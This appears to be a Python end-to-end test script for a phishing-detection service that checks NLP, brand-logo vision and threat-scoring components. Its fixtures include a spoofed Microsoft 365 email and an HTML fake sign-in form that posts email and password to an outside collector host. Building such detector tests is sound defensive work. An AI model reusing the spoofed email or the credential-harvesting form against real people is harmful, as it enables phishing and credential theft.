"""End-to-end verification of real ML models (DistilBERT, YOLO11n, RTMDet-M) + API + SQLite."""
from __future__ import annotations

import asyncio
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from app.core.config import get_settings
from app.db.database import get_session_factory, init_db
from app.services.nlp_engine import get_nlp_engine
from app.services.pipeline import run_investigation_pipeline
from app.services.vision_engine import get_vision_engine


async def main() -> None:
    settings = get_settings()
    await init_db()

    nlp = get_nlp_engine()
    print("NLP backend:", nlp._backend_name)
    phish = nlp.analyze(
        subject="URGENT: Account Suspended",
        body_text="Your account requires immediate verification. Click here to confirm your password within 24 hours.",
    )
    print("NLP Phishing:", phish.model_backend, phish.distilbert_prediction, phish.distilbert_confidence, phish.overall_nlp_risk)

    safe = nlp.analyze(
        subject="Team Lunch",
        body_text="Hi team, let us meet at 1 PM in the cafeteria for lunch.",
    )
    print("NLP Safe:", safe.model_backend, safe.distilbert_prediction, safe.distilbert_confidence, safe.overall_nlp_risk)

    vision = get_vision_engine()
    print("Vision backend:", vision._backend_name)
    sample_img = settings.base_dir / "vision" / "brand-logo-detection" / "samples" / "zara.png"
    if sample_img.is_file():
        vres = vision.analyze(image_bytes=sample_img.read_bytes(), landing_url="https://fake-zara-login.xyz")
        print("Vision on zara.png:", vres.vision_backend, vres.detected_primary_brand, vres.detected_brand_confidence, vres.brand_domain_mismatch)

    factory = get_session_factory()
    async with factory() as db:
        report = await run_investigation_pipeline(
            db=db,
            raw_eml_bytes=(
                b'From: "Microsoft 365" <security@login-microsoft-portal.xyz>\r\n'
                b"Authentication-Results: mx.corp.local; spf=fail; dkim=fail; dmarc=fail\r\n"
                b"Subject: Immediate verification required\r\n"
                b"Content-Type: text/html\r\n\r\n"
                b'<p>Verify your password immediately.</p><a href="http://login-microsoft-portal.xyz/auth">https://office.com</a>'
            ),
            html_content=(
                '<html><head><title>Microsoft 365 Sign in</title></head><body>'
                '<form action="http://collector.ru/post" method="POST">'
                '<input type="email" name="email"/><input type="password" name="password"/>'
                '<button>Sign In</button></form></body></html>'
            ),
            enable_live_dns=False,
            enable_web_sandbox=False,
            enable_slm=False,
        )
        print("Pipeline report:", report.investigation_id, report.threat_fusion.threat_score, report.threat_fusion.severity)


if __name__ == "__main__":
    asyncio.run(main())
